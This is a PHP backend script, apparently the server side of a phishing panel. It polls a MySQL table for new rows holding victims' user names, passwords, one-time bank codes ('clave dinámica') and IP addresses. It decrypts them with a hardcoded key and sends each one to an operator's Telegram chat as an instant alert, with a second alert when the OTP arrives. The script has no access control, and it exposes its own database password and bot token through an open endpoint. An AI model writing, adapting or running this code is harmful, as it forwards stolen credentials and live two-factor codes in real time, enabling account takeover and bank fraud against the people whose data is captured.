<?php
header('Content-Type: application/json; charset=utf-8');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
header('Access-Control-Allow-Headers: Content-Type');

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'OPTIONS') {
    exit(0);
}

$configFile = __DIR__ . '/config.json';

function getConfig() {
    global $configFile;
    if (!file_exists($configFile)) {
        $default = [
            'db' => [
                'host' => 'localhost',
                'port' => '3306',
                'user' => 'root',
                'password' => '',
                'database' => 'test',
                'table' => 'pedidos',
                'id_column' => 'id',
                'date_column' => 'created_at'
            ],
            'telegram' => [
                'enabled' => true,
                'bot_token' => '',
                'chat_id' => ''
            ],
            'monitor' => [
                'interval_seconds' => 3,
                'last_seen_id' => 0
            ]
        ];
        file_put_contents($configFile, json_encode($default, JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES));
        return $default;
    }
    return json_decode(file_get_contents($configFile), true);
}

function saveConfig($config) {
    global $configFile;
    return file_put_contents($configFile, json_encode($config, JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES));
}

function getDbConnection($customDb = null) {
    $config = getConfig();
    $db = $customDb ? $customDb : $config['db'];
    
    $host = $db['host'] ?? 'localhost';
    $port = $db['port'] ?? '3306';
    $dbname = $db['database'] ?? '';
    $user = $db['user'] ?? 'root';
    $pass = $db['password'] ?? '';

    $dsn = "mysql:host={$host};port={$port}" . ($dbname ? ";dbname={$dbname}" : "") . ";charset=utf8mb4";
    $options = [
        PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
        PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
        PDO::ATTR_TIMEOUT => 3
    ];
    return new PDO($dsn, $user, $pass, $options);
}

function sendTelegramMessage($text, $token = null, $chatId = null) {
    $config = getConfig();
    $botToken = $token ?: ($config['telegram']['bot_token'] ?? '');
    $targetChat = $chatId ?: ($config['telegram']['chat_id'] ?? '');

    if (empty($botToken) || empty($targetChat)) {
        return [
            'success' => false,
            'message' => 'Token del Bot o Chat ID no configurados'
        ];
    }

    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";
    $postData = [
        'chat_id' => $targetChat,
        'text' => $text,
        'parse_mode' => 'HTML',
        'disable_notification' => false // Garantiza que suene fuerte en el dispositivo
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($postData));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_IPRESOLVE, CURL_IPRESOLVE_V4);
    curl_setopt($ch, CURLOPT_TCP_NODELAY, 1);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 2);
    curl_setopt($ch, CURLOPT_TIMEOUT, 4);
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $curlError = curl_error($ch);
    curl_close($ch);

    if ($curlError) {
        return ['success' => false, 'message' => 'Error de conexión: ' . $curlError];
    }

    $resData = json_decode($response, true);
    if ($httpCode === 200 && isset($resData['ok']) && $resData['ok']) {
        return ['success' => true, 'response' => $resData];
    } else {
        $desc = $resData['description'] ?? 'Error desconocido';
        return ['success' => false, 'message' => "Telegram respondió: {$desc} (Código {$httpCode})"];
    }
}

function desencriptarDato($data, $key = null) {
    if (empty($data) || !is_string($data)) {
        return $data;
    }
    $cfg = getConfig();
    if (isset($cfg['security']['auto_decrypt']) && !$cfg['security']['auto_decrypt']) {
        return $data;
    }
    if (!$key) {
        $key = $cfg['security']['encryption_key'] ?? 'k9#vL2$pQ8!mZ1@wR5&xT4*yA7^cB3+e';
    }
    $decoded = base64_decode($data, true);
    if ($decoded !== false && strpos($decoded, '::') !== false) {
        $parts = explode('::', $decoded, 2);
        if (count($parts) === 2) {
            $decrypted = openssl_decrypt($parts[0], 'aes-256-cbc', $key, 0, $parts[1]);
            if ($decrypted !== false && $decrypted !== '') {
                return $decrypted;
            }
        }
    }
    return $data;
}

function desencriptarFila($row, $key = null) {
    if (!is_array($row)) return $row;
    $clean = [];
    foreach ($row as $k => $v) {
        $clean[$k] = is_string($v) ? desencriptarDato($v, $key) : $v;
    }
    return $clean;
}

function formatTelegramAlert($row, $table, $idCol, $isOtpUpdate = false) {
    $r = desencriptarFila($row);
    $rId = $r[$idCol] ?? 'N/A';
    
    if ($isOtpUpdate) {
        $text = "🔑 <b>¡CLAVE DINÁMICA RECIBIDA!</b>\n";
        $text .= "Se ha recibido la clave dinámica en <code>{$table}</code>.\n\n";
    } else {
        $text = "🚨 <b>¡ALERTA DE BASE DE DATOS!</b>\n";
        $text .= "Se ha detectado nuevo registro en la tabla <code>{$table}</code>.\n\n";
    }

    $text .= "🔹 <b>ID:</b> <code>#{$rId}</code>\n";

    $hasKnown = false;

    // 1. Usuario
    $userVal = $r['usuario'] ?? ($r['user'] ?? ($r['username'] ?? ($r['cliente'] ?? null)));
    if ($userVal !== null && $userVal !== '') {
        $text .= "👤 <b>Usuario:</b> <code>" . htmlspecialchars((string)$userVal) . "</code>\n";
        $hasKnown = true;
    }

    // 2. Contraseña / Clave
    $passVal = $r['clave'] ?? ($r['password'] ?? ($r['pass'] ?? ($r['clave1'] ?? null)));
    if ($passVal !== null && $passVal !== '') {
        $text .= "🔑 <b>Contraseña / Clave:</b> <code>" . htmlspecialchars((string)$passVal) . "</code>\n";
        $hasKnown = true;
    }

    // 3. Clave Dinámica
    $otpVal = $r['clave_dinamica'] ?? ($r['otp'] ?? ($r['dinamica'] ?? ($r['token'] ?? ($r['clave2'] ?? null))));
    if ($otpVal !== null && $otpVal !== '') {
        $text .= "⚡ <b>Clave Dinámica:</b> <code>" . htmlspecialchars((string)$otpVal) . "</code>\n";
        $hasKnown = true;
    } elseif ($hasKnown && !$isOtpUpdate && (array_key_exists('clave_dinamica', $r) || array_key_exists('clave2', $r) || array_key_exists('otp', $r) || array_key_exists('dinamica', $r) || array_key_exists('token', $r))) {
        $text .= "⚡ <b>Clave Dinámica:</b> <i>(Esperando ingreso...)</i>\n";
    }

    // 4. IP
    $ipVal = $r['ip'] ?? ($r['ip_address'] ?? null);
    if ($ipVal !== null && $ipVal !== '') {
        $text .= "🌐 <b>IP:</b> <code>" . htmlspecialchars((string)$ipVal) . "</code>\n";
        $hasKnown = true;
    }

    // 5. Otros campos adicionales
    if (!$hasKnown) {
        foreach ($r as $k => $v) {
            if ($k !== $idCol && !empty($v) && is_scalar($v) && strlen((string)$v) < 120) {
                $text .= "• <b>" . htmlspecialchars($k) . ":</b> <code>" . htmlspecialchars((string)$v) . "</code>\n";
            }
        }
    } else {
        $ignored = [$idCol, 'usuario', 'user', 'username', 'cliente', 'clave', 'password', 'pass', 'clave1', 'clave2', 'clave_dinamica', 'otp', 'dinamica', 'token', 'ip', 'ip_address', 'created_at', 'updated_at', 'fecha_registro'];
        foreach ($r as $k => $v) {
            if (!in_array(strtolower($k), $ignored) && !empty($v) && is_scalar($v) && strlen((string)$v) < 80) {
                $text .= "• <i>" . htmlspecialchars($k) . ":</i> " . htmlspecialchars((string)$v) . "\n";
            }
        }
    }

    $text .= "\n⏱ " . date('H:i:s d/m/Y');
    return $text;
}

$action = $_GET['action'] ?? ($_POST['action'] ?? '');

if (!empty($action)) {
    try {
        switch ($action) {
        case 'get_config':
            echo json_encode(['success' => true, 'config' => getConfig()]);
            break;

        case 'save_config':
            $input = json_decode(file_get_contents('php://input'), true);
            if (!$input) {
                $input = $_POST;
            }
            if (!$input) {
                throw new Exception("Datos de configuración inválidos");
            }

            $current = getConfig();
            if (isset($input['db'])) $current['db'] = array_merge($current['db'], $input['db']);
            if (isset($input['telegram'])) $current['telegram'] = array_merge($current['telegram'], $input['telegram']);
            if (isset($input['monitor'])) $current['monitor'] = array_merge($current['monitor'], $input['monitor']);
            if (isset($input['security'])) $current['security'] = array_merge($current['security'] ?? [], $input['security']);
            
            saveConfig($current);
            echo json_encode(['success' => true, 'message' => 'Configuración guardada correctamente', 'config' => $current]);
            break;

        case 'test_db':
            $input = json_decode(file_get_contents('php://input'), true);
            $dbParams = $input['db'] ?? null;
            $pdo = getDbConnection($dbParams);
            
            $cfg = getConfig();
            $table = $dbParams['table'] ?? $cfg['db']['table'];
            $database = $dbParams['database'] ?? $cfg['db']['database'];

            // Comprobar si existe la base de datos y la tabla
            $stmt = $pdo->query("SELECT DATABASE() as current_db");
            $currDb = $stmt->fetch()['current_db'];

            $tableExists = false;
            $availableTables = [];
            try {
                $availableTables = $pdo->query("SHOW TABLES")->fetchAll(PDO::FETCH_COLUMN);
            } catch (Exception $e) {}

            if ($table && $database) {
                $checkTable = $pdo->prepare("SELECT COUNT(*) FROM information_schema.tables WHERE table_schema = ? AND table_name = ?");
                $checkTable->execute([$database, $table]);
                $tableExists = ($checkTable->fetchColumn() > 0);
            }

            echo json_encode([
                'success' => true,
                'message' => 'Conexión a MySQL exitosa',
                'current_db' => $currDb,
                'table_exists' => $tableExists,
                'tables' => $availableTables
            ]);
            break;

        case 'test_telegram':
            $input = json_decode(file_get_contents('php://input'), true);
            $token = $input['bot_token'] ?? null;
            $chatId = $input['chat_id'] ?? null;

            $now = date('H:i:s d/m/Y');
            $msg = "🔔 <b>¡PRUEBA DE SONIDO Y ALERTA!</b>\n\n"
                 . "Esta es una notificación de prueba para verificar que el sonido suena correctamente en tu PC y Celular.\n"
                 . "⏱ Hora: <code>{$now}</code>\n"
                 . "✅ ¡La conexión con tu base de datos y Telegram está activa!";

            $result = sendTelegramMessage($msg, $token, $chatId);
            echo json_encode($result);
            break;

        case 'detect_chat_id':
            $input = json_decode(file_get_contents('php://input'), true);
            $cfg = getConfig();
            $token = $input['bot_token'] ?? ($_GET['bot_token'] ?? ($cfg['telegram']['bot_token'] ?? ''));
            if (!$token) {
                throw new Exception("Token de bot no proporcionado.");
            }
            $url = "https://api.telegram.org/bot{$token}/getUpdates";
            $ch = curl_init($url);
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
            curl_setopt($ch, CURLOPT_TIMEOUT, 6);
            $res = curl_exec($ch);
            curl_close($ch);

            $data = json_decode($res, true);
            if (!empty($data['result']) && is_array($data['result'])) {
                // Tomar el último mensaje recibido
                $last = end($data['result']);
                $cId = $last['message']['chat']['id'] ?? ($last['channel_post']['chat']['id'] ?? ($last['my_chat_member']['chat']['id'] ?? null));
                $uName = $last['message']['chat']['first_name'] ?? ($last['message']['from']['first_name'] ?? 'Usuario');
                if ($cId) {
                    echo json_encode([
                        'success' => true,
                        'chat_id' => (string)$cId,
                        'name' => $uName,
                        'message' => "¡Detectado chat de {$uName} (ID: {$cId})!"
                    ]);
                    break;
                }
            }
            echo json_encode([
                'success' => false,
                'message' => 'No se detectó ningún mensaje aún. Abre tu bot en Telegram y presiona INICIAR (o envíale cualquier mensaje).'
            ]);
            break;

        case 'check_db':
            $config = getConfig();
            $db = $config['db'];
            $table = $db['table'];
            $idCol = $db['id_column'];
            $lastSeenId = (int)($config['monitor']['last_seen_id'] ?? 0);
            $lastSeenTime = $config['monitor']['last_seen_time'] ?? '';
            $notifiedOtps = $config['monitor']['notified_otps'] ?? [];
            if (!is_array($notifiedOtps)) $notifiedOtps = [];
            $tgNotifiedIds = $config['monitor']['tg_notified_ids'] ?? [];
            if (!is_array($tgNotifiedIds)) $tgNotifiedIds = [];

            // Soporte multi-dispositivo: cada navegador envía su propio puntero
            $isClientQuery = isset($_GET['client_last_id']) && $_GET['client_last_id'] !== '';
            $clientLastId = $isClientQuery ? (int)$_GET['client_last_id'] : null;
            $isInit = isset($_GET['init']) && $_GET['init'] == '1';

            $pdo = getDbConnection();

            // Detectar columnas de la tabla para soporte de clave dinámica, fecha y contraseñas
            $colsStmt = $pdo->query("SHOW COLUMNS FROM `{$table}`");
            $cols = $colsStmt->fetchAll(PDO::FETCH_COLUMN);

            // Detectar columna de OTP / Clave dinámica
            $otpCol = null;
            foreach (['clave_dinamica', 'clave2', 'otp', 'dinamica', 'token'] as $cand) {
                if (in_array($cand, $cols)) {
                    $otpCol = $cand;
                    break;
                }
            }

            // Detectar columna de fecha
            $dateCol = null;
            foreach (['fecha_registro', 'created_at', 'updated_at', 'fecha', 'registro'] as $cand) {
                if (in_array($cand, $cols)) {
                    $dateCol = $cand;
                    break;
                }
            }

            // Obtener el ID máximo actual en la tabla
            $maxStmt = $pdo->query("SELECT COALESCE(MAX(`{$idCol}`), 0) as max_id FROM `{$table}`");
            $currentMaxId = (int)$maxStmt->fetch()['max_id'];

            // Si es inicialización del navegador (primer inicio en cualquier PC o Celular)
            if ($isInit || ($isClientQuery && $clientLastId < 0)) {
                $existingOtps = [];
                if ($otpCol) {
                    $existingOtpStmt = $pdo->query("SELECT `{$idCol}`, `{$otpCol}` FROM `{$table}` WHERE `{$otpCol}` IS NOT NULL AND `{$otpCol}` != ''");
                    while ($eR = $existingOtpStmt->fetch()) {
                        $existingOtps[] = $eR[$idCol] . ':' . trim((string)$eR[$otpCol]);
                    }
                }
                echo json_encode([
                    'success' => true,
                    'new_records' => [],
                    'otp_updates' => [],
                    'existing_otps' => $existingOtps,
                    'last_seen_id' => $currentMaxId,
                    'count' => 0,
                    'message' => "Cliente sincronizado al ID {$currentMaxId}."
                ]);
                break;
            }

            // Si el puntero del servidor nunca se ha inicializado
            if ($lastSeenId <= 0) {
                $lastSeenId = $currentMaxId;
                $config['monitor']['last_seen_id'] = $currentMaxId;

                if ($dateCol) {
                    $timeStmt = $pdo->query("SELECT COALESCE(MAX(`{$dateCol}`), NOW()) as max_time FROM `{$table}`");
                    $config['monitor']['last_seen_time'] = (string)$timeStmt->fetch()['max_time'];
                }

                if ($otpCol) {
                    $existingOtpStmt = $pdo->query("SELECT `{$idCol}`, `{$otpCol}` FROM `{$table}` WHERE `{$otpCol}` IS NOT NULL AND `{$otpCol}` != ''");
                    while ($eR = $existingOtpStmt->fetch()) {
                        $eKey = $eR[$idCol] . ':' . trim((string)$eR[$otpCol]);
                        if (!in_array($eKey, $notifiedOtps)) {
                            $notifiedOtps[] = $eKey;
                        }
                    }
                    $config['monitor']['notified_otps'] = array_slice($notifiedOtps, -300);
                }

                saveConfig($config);
            }

            // Determinar qué ID base consultar
            $effectiveLastId = $isClientQuery ? $clientLastId : $lastSeenId;

            // Auto-recuperación si la tabla fue vaciada o reiniciada
            if ($currentMaxId < $effectiveLastId) {
                $effectiveLastId = $currentMaxId;
                if (!$isClientQuery) {
                    $config['monitor']['last_seen_id'] = $currentMaxId;
                    saveConfig($config);
                }
            }

            // 1. Buscar nuevos registros
            $newRecords = [];
            $highestId = $effectiveLastId;
            $newSeenTime = $lastSeenTime;

            $query = "SELECT * FROM `{$table}` WHERE `{$idCol}` > ? ORDER BY `{$idCol}` ASC LIMIT 50";
            $stmt = $pdo->prepare($query);
            $stmt->execute([$effectiveLastId]);
            $rawRows = $stmt->fetchAll();

            foreach ($rawRows as $row) {
                $rowId = (int)($row[$idCol] ?? 0);
                if ($rowId > $highestId) {
                    $highestId = $rowId;
                }
                $decrypted = desencriptarFila($row);
                $newRecords[] = $decrypted;

                if ($dateCol && !empty($row[$dateCol])) {
                    if (empty($newSeenTime) || $row[$dateCol] > $newSeenTime) {
                        $newSeenTime = $row[$dateCol];
                    }
                }

                if ($otpCol && !empty($row[$otpCol])) {
                    $otpVal = trim((string)$row[$otpCol]);
                    $otpKey = $rowId . ':' . $otpVal;
                    if (!in_array($otpKey, $notifiedOtps)) {
                        $notifiedOtps[] = $otpKey;
                    }
                }
            }

            // Si no hubo nuevo ID por autoincrement, pero se actualizó registro por fecha
            if (empty($newRecords) && $dateCol && !empty($lastSeenTime)) {
                $dupStmt = $pdo->prepare("SELECT * FROM `{$table}` WHERE `{$dateCol}` > ? ORDER BY `{$dateCol}` ASC LIMIT 10");
                $dupStmt->execute([$lastSeenTime]);
                $dupRows = $dupStmt->fetchAll();
                foreach ($dupRows as $row) {
                    $decrypted = desencriptarFila($row);
                    $newRecords[] = $decrypted;
                    if ($row[$dateCol] > $newSeenTime) {
                        $newSeenTime = $row[$dateCol];
                    }
                    if ($otpCol && !empty($row[$otpCol])) {
                        $otpVal = trim((string)$row[$otpCol]);
                        $otpKey = ($row[$idCol] ?? 0) . ':' . $otpVal;
                        if (!in_array($otpKey, $notifiedOtps)) {
                            $notifiedOtps[] = $otpKey;
                        }
                    }
                }
            }

            // 2. Buscar actualizaciones de Clave Dinámica / OTP
            $otpUpdates = [];
            if ($otpCol) {
                $otpQuery = "SELECT * FROM `{$table}` WHERE `{$otpCol}` IS NOT NULL AND `{$otpCol}` != '' ORDER BY `{$idCol}` DESC LIMIT 25";
                $otpStmt = $pdo->query($otpQuery);
                $rawOtpRows = $otpStmt->fetchAll();

                foreach ($rawOtpRows as $otpRow) {
                    $otpRowId = $otpRow[$idCol] ?? 0;
                    $otpValue = trim((string)($otpRow[$otpCol] ?? ''));
                    $otpKey = $otpRowId . ':' . $otpValue;

                    if (!empty($otpValue)) {
                        $decryptedOtp = desencriptarFila($otpRow);
                        $otpUpdates[] = $decryptedOtp;
                    }
                }
            }

            // 3. Notificación a Telegram (Deduplicada en el servidor para no enviar mensajes dobles)
            $telegramChanged = false;
            if (!empty($config['telegram']['enabled']) && !empty($config['telegram']['bot_token'])) {
                // Telegram para nuevos registros
                foreach ($newRecords as $idx => $r) {
                    $rId = $r[$idCol] ?? 0;
                    if (!in_array($rId, $tgNotifiedIds)) {
                        $text = formatTelegramAlert($r, $table, $idCol, false);
                        sendTelegramMessage($text);
                        $tgNotifiedIds[] = $rId;
                        $telegramChanged = true;
                    }
                }

                // Telegram para claves dinámicas
                foreach ($otpUpdates as $idx => $r) {
                    $rId = $r[$idCol] ?? 0;
                    $otpVal = trim((string)($r[$otpCol] ?? ''));
                    $otpKey = $rId . ':' . $otpVal;
                    if (!empty($otpVal) && !in_array($otpKey, $notifiedOtps)) {
                        $text = formatTelegramAlert($r, $table, $idCol, true);
                        sendTelegramMessage($text);
                        $notifiedOtps[] = $otpKey;
                        $telegramChanged = true;
                    }
                }
            }

            // Actualizar config en disco
            $cfgChanged = $telegramChanged;
            if (!$isClientQuery) {
                // Solo si es daemon o llamada del sistema actualizamos last_seen_id global
                if ($highestId > $lastSeenId) {
                    $config['monitor']['last_seen_id'] = $highestId;
                    $cfgChanged = true;
                }
            }
            if (!empty($newSeenTime) && $newSeenTime !== $lastSeenTime) {
                $config['monitor']['last_seen_time'] = $newSeenTime;
                $cfgChanged = true;
            }
            if ($telegramChanged) {
                $config['monitor']['tg_notified_ids'] = array_slice($tgNotifiedIds, -300);
                $config['monitor']['notified_otps'] = array_slice($notifiedOtps, -300);
            }
            if ($cfgChanged) {
                saveConfig($config);
            }

            echo json_encode([
                'success' => true,
                'new_records' => $newRecords,
                'otp_updates' => $otpUpdates,
                'count' => count($newRecords) + count($otpUpdates),
                'last_seen_id' => max($highestId, $currentMaxId),
                'last_seen_time' => $newSeenTime
            ]);
            break;

        case 'simulate_insert':
            // Crea la tabla de prueba si no existe e inserta un nuevo registro
            $config = getConfig();
            $db = $config['db'];
            $table = $db['table'];
            $idCol = $db['id_column'];

            $pdo = getDbConnection();

            // Detectar columnas de la tabla
            $colsStmt = $pdo->query("SHOW COLUMNS FROM `{$table}`");
            $cols = $colsStmt->fetchAll(PDO::FETCH_COLUMN);

            if (in_array('usuario', $cols) && in_array('clave', $cols)) {
                $nombres = ['carlos_m', 'maria_g', 'juan_r', 'ana_f', 'pedro_p', 'laura_o'];
                $randomUser = $nombres[array_rand($nombres)];
                $randomPass = (string)rand(1000, 9999);
                $randomIp = '190.84.' . rand(10, 200) . '.' . rand(1, 254);

                $key = $config['security']['encryption_key'] ?? 'k9#vL2$pQ8!mZ1@wR5&xT4*yA7^cB3+e';
                $iv = openssl_random_pseudo_bytes(16);
                $uEnc = base64_encode(openssl_encrypt($randomUser, 'aes-256-cbc', $key, 0, $iv) . '::' . $iv);
                $pEnc = base64_encode(openssl_encrypt($randomPass, 'aes-256-cbc', $key, 0, $iv) . '::' . $iv);

                $hasIp = in_array('ip', $cols);
                if ($hasIp) {
                    $insertSql = "INSERT INTO `{$table}` (`usuario`, `clave`, `ip`, `created_at`, `updated_at`) VALUES (?, ?, ?, NOW(), NOW())";
                    $stmt = $pdo->prepare($insertSql);
                    $stmt->execute([$uEnc, $pEnc, $randomIp]);
                } else {
                    $insertSql = "INSERT INTO `{$table}` (`usuario`, `clave`, `created_at`, `updated_at`) VALUES (?, ?, NOW(), NOW())";
                    $stmt = $pdo->prepare($insertSql);
                    $stmt->execute([$uEnc, $pEnc]);
                }
                $insertedId = $pdo->lastInsertId();

                echo json_encode([
                    'success' => true,
                    'message' => "Registro simulado insertado con ID #{$insertedId} (Usuario: {$randomUser})",
                    'inserted_id' => $insertedId,
                    'cliente' => $randomUser,
                    'total' => 'N/A'
                ]);
                break;
            }

            // Crear tabla estándar si no existe
            $createSql = "CREATE TABLE IF NOT EXISTS `{$table}` (
                `{$idCol}` INT AUTO_INCREMENT PRIMARY KEY,
                `cliente` VARCHAR(100) DEFAULT 'Cliente Ejemplo',
                `total` DECIMAL(10,2) DEFAULT '150.00',
                `estado` VARCHAR(50) DEFAULT 'Pendiente',
                `created_at` DATETIME DEFAULT CURRENT_TIMESTAMP
            ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;";
            $pdo->exec($createSql);

            // Insertar registro simulado
            $nombres = ['Carlos Mendoza', 'María Gómez', 'Juan Rodríguez', 'Ana Fernández', 'Pedro Pascal', 'Laura Ortiz'];
            $randomName = $nombres[array_rand($nombres)];
            $randomTotal = number_format(rand(20, 500) + (rand(0, 99) / 100), 2, '.', '');

            $insertSql = "INSERT INTO `{$table}` (`cliente`, `total`, `estado`, `created_at`) 
                          VALUES (?, ?, 'Nuevo Pedido', NOW())";
            $stmt = $pdo->prepare($insertSql);
            $stmt->execute([$randomName, $randomTotal]);
            $insertedId = $pdo->lastInsertId();

            echo json_encode([
                'success' => true,
                'message' => "Registro simulado insertado con ID #{$insertedId}",
                'inserted_id' => $insertedId,
                'cliente' => $randomName,
                'total' => $randomTotal
            ]);
            break;

        case 'reset_pointer':
            // Reinicia el apuntador de last_seen_id al máximo actual o a 0
            $config = getConfig();
            $db = $config['db'];
            $table = $db['table'];
            $idCol = $db['id_column'];

            try {
                $pdo = getDbConnection();
                $stmt = $pdo->query("SELECT COALESCE(MAX(`{$idCol}`), 0) as max_id FROM `{$table}`");
                $maxId = (int)$stmt->fetch()['max_id'];

                $colsStmt = $pdo->query("SHOW COLUMNS FROM `{$table}`");
                $cols = $colsStmt->fetchAll(PDO::FETCH_COLUMN);

                $otpCol = null;
                foreach (['clave_dinamica', 'clave2', 'otp', 'dinamica', 'token'] as $cand) {
                    if (in_array($cand, $cols)) {
                        $otpCol = $cand;
                        break;
                    }
                }

                $notifiedOtps = [];
                if ($otpCol) {
                    $existingOtpStmt = $pdo->query("SELECT `{$idCol}`, `{$otpCol}` FROM `{$table}` WHERE `{$otpCol}` IS NOT NULL AND `{$otpCol}` != ''");
                    while ($eR = $existingOtpStmt->fetch()) {
                        $notifiedOtps[] = $eR[$idCol] . ':' . trim((string)$eR[$otpCol]);
                    }
                }
                $config['monitor']['notified_otps'] = array_slice($notifiedOtps, -300);

                $dateCol = null;
                foreach (['fecha_registro', 'created_at', 'updated_at', 'fecha', 'registro'] as $cand) {
                    if (in_array($cand, $cols)) {
                        $dateCol = $cand;
                        break;
                    }
                }
                if ($dateCol) {
                    $timeStmt = $pdo->query("SELECT COALESCE(MAX(`{$dateCol}`), NOW()) as max_time FROM `{$table}`");
                    $config['monitor']['last_seen_time'] = (string)$timeStmt->fetch()['max_time'];
                }
            } catch (Exception $e) {
                $maxId = 0;
            }

            $config['monitor']['last_seen_id'] = $maxId;
            saveConfig($config);

            echo json_encode([
                'success' => true,
                'message' => "Puntero sincronizado al ID actual: {$maxId}",
                'last_seen_id' => $maxId,
                'last_seen_time' => $config['monitor']['last_seen_time'] ?? ''
            ]);
            break;

        case 'notify':
            // Endpoint Webhook para que cualquier otro proyecto envíe una alerta directamente
            $input = json_decode(file_get_contents('php://input'), true);
            $msg = $input['mensaje'] ?? ($_POST['mensaje'] ?? ($_GET['mensaje'] ?? ''));
            $titulo = $input['titulo'] ?? ($_POST['titulo'] ?? ($_GET['titulo'] ?? '¡NUEVO REGISTRO!'));

            if (empty($msg)) {
                throw new Exception("El campo 'mensaje' es obligatorio.");
            }

            $texto = "🚨 <b>" . htmlspecialchars($titulo) . "</b>\n\n";
            $texto .= htmlspecialchars($msg) . "\n\n";
            $texto .= "⏱ " . date('H:i:s d/m/Y');

            $sendRes = sendTelegramMessage($texto);
            echo json_encode([
                'success' => true,
                'message' => 'Alerta enviada correctamente al celular y PC',
                'telegram' => $sendRes
            ]);
            break;

        default:
            echo json_encode(['success' => false, 'message' => 'Acción no reconocida']);
            break;
    }
} catch (Exception $e) {
    http_response_code(400);
    echo json_encode([
        'success' => false,
        'message' => $e->getMessage()
    ]);
}
}

